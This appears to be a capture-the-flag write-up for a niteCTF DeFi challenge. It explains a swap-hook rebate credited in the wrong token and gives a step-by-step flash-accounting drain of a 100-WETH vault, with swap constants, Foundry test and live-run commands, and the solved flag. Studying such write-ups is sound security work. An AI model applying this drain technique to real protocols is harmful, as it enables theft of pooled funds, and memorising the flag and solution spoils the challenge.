# Hook's Exchange Services (Chall2) — niteCTF

**Category:** blockchain / DeFi pwn
**Goal:** `Setup.isSolved()` → `weth.balanceOf(vault) < 1 ether` (drain the 100-WETH pool).
**Flag:** `nite{y0u_s70le_fr0m_c4p741n_h00k_r3sp3ct}`
**Status:** SOLVED. forge test passes against the real contracts; live instance drained
(`isSolved() == true`, vault WETH = 0.595135934573714488).

## The system

A Uniswap-v4-style **singleton vault** with **flash accounting**:

- `unlock(data)` sets a transient `LOCK`, calls back `msg.sender.unlockCallback(data)`,
  then **requires `NZ_COUNT == 0`** — every per-token delta must be back to zero or the
  whole transaction reverts.
- Inside the callback you may `swap`, `take` (withdraw a positive delta), `settle` (pay a
  negative delta). `_apply` tracks `deltas[token][user]` and maintains `NZ_COUNT` (the
  count of currently-nonzero deltas).
- Pool: 100 WETH / 100000 NITE, fee 3000 (0.3%). A `RewardHook` runs on every swap.

## The bug — rebate denominated in the wrong token

`RewardHook.beforeSwap` computes a rebate from the **input** amount:

```solidity
uint256 rebate = uint256(amt) * key.fee / 1e6 / 2;   // amt = amtIn (INPUT token)
```

`afterSwap` returns it, and `Vault.swap` applies it to the **output** side:

```solidity
int256 hd = IHook(key.hook).afterSwap(...);
if (zeroForOne) a1 -= hd; else a0 -= hd;   // credit rebate in the OUTPUT token
_apply(key.token0, msg.sender, -a0);
_apply(key.token1, msg.sender, -a1);
```

Reserves only moved by `inp`/`out`; the rebate is **phantom credit**. And it's sized in
the *input* token's magnitude but paid in the *output* token. Swap cheap **NITE** in for
scarce **WETH** out and the rebate (`amtIn_NITE * 0.0015`) is credited as **WETH** — about
**1000× its real value** (pool price is 1000 NITE/WETH).

## The exploit — zero-capital flash drain

Flash accounting means no starting capital: open deltas during the callback, close them by
the end. We only ever `take` (never `settle`), so the exploit needs **no tokens and no
approvals**.

```
unlock -> unlockCallback:
  1. swap NITE->WETH, in = 66430 NITE
       out_weth   = 39.84   (real AMM output)
       rebate_weth= 99.645  (phantom — the bug)
       => WETH delta +139.49 , NITE delta -66430
  2. swap WETH->NITE, in = 40.0828 WETH      (repay the NITE debt)
       out_nite   = 66430   => NITE delta +0.06 (>=0, takeable)
       => WETH delta +99.40
  3. take NITE 0.06   -> NITE delta 0
     take WETH 99.40  -> WETH delta 0 , vault WETH = 100 - 99.40 = 0.595 ether  (< 1)
  NZ_COUNT == 0 -> unlock succeeds.
```

The window is fundamental: you must remove **>99** of 100 WETH, and `take` can't exceed
the vault's balance (100), so the final WETH delta must land in `(99, 100]`. `X=66430`
centres it at vault ≈ 0.595 for rounding margin.

## Reproduce / verify

**Economic verification (no EVM, integer-exact sim of the contract math):**

```bash
cd exploit/sim
python3 -I solve_search.py
# CHOSEN  X = 66430 NITE , Y = 40.082780 WETH
# RESULT: vault WETH = 0.595135935 ether  (<1 ? True)   NZ_COUNT=0 (valid unlock? True)
```

**End-to-end against the real contracts (Foundry):**

```bash
cd exploit
forge install foundry-rs/forge-std
forge test -vv            # deploys Setup{value:100 ether}, runs Exploit, asserts isSolved
```

> Note: the shipped `Setup.sol` imports `./src/Vault.sol` etc., but the handout ships the
> library contracts flat. This project restores the `src/` layout so it compiles.

**Live run against the instance** (`.env` has `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR`):

```bash
cd exploit
SETUP=<SETUP_CONTRACT_ADDR> forge script script/Run.s.sol \
  --rpc-url "$RPC_URL" --private-key "$PRIVKEY" --broadcast
# then collect the flag from the challenge launcher once isSolved() == true
```

## Files

- `exploit/Exploit.sol` — the `IUnlockCallback` drain (constants from the sim).
- `exploit/test/Exploit.t.sol` — forge test: deploy Setup, run, assert `isSolved`.
- `exploit/script/Run.s.sol` — live deploy+run script.
- `exploit/sim/sim.py`, `solve_search.py` — integer-exact AMM/flash-accounting sim that
  proves the drain and emits the exact `X`/`Y` constants.
- `exploit/src/`, `exploit/Setup.sol` — handout contracts in a compilable layout.
